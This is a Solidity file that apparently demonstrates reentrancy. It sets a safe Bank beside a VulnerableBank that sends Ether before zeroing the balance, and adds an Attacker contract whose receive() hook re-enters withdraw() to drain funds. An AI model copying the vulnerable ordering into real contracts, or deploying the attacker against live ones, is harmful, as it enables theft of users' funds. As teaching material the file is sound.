// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

interface IBank {
    function deposit() external payable;

    function withdraw() external;
}

contract Bank {
    event Deposit(address indexed, uint256);
    event Withdrawal(address indexed, uint256);

    error NothingToWithdraw();
    error TransferFailed();

    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }

    function withdraw() public {
        uint256 amount = balances[msg.sender];
        if (amount == 0) {
            revert NothingToWithdraw();
        }
        balances[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: amount}("");
        if (!ok) {
            revert TransferFailed();
        }
        emit Withdrawal(msg.sender, amount);
    }
}

contract VulnerableBank {
    event Deposit(address indexed, uint256);
    event Withdrawal(address indexed, uint256);

    error NothingToWithdraw();
    error TransferFailed();

    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }

    function withdraw() public {
        uint256 amount = balances[msg.sender];
        if (amount == 0) {
            revert NothingToWithdraw();
        }
        (bool ok, ) = msg.sender.call{value: amount}("");
        if (!ok) {
            revert TransferFailed();
        }
        balances[msg.sender] = 0;
        emit Withdrawal(msg.sender, amount);
    }
}

contract Attacker {
    uint256 public constant MAX_REENTRIES = 10;

    IBank public immutable bank;
    uint256 public reentries;

    constructor(IBank target) {
        bank = target;
    }

    receive() external payable {
        if (address(bank).balance >= msg.value && reentries < MAX_REENTRIES) {
            reentries += 1;
            bank.withdraw();
        }
    }

    function attack() public payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }
}
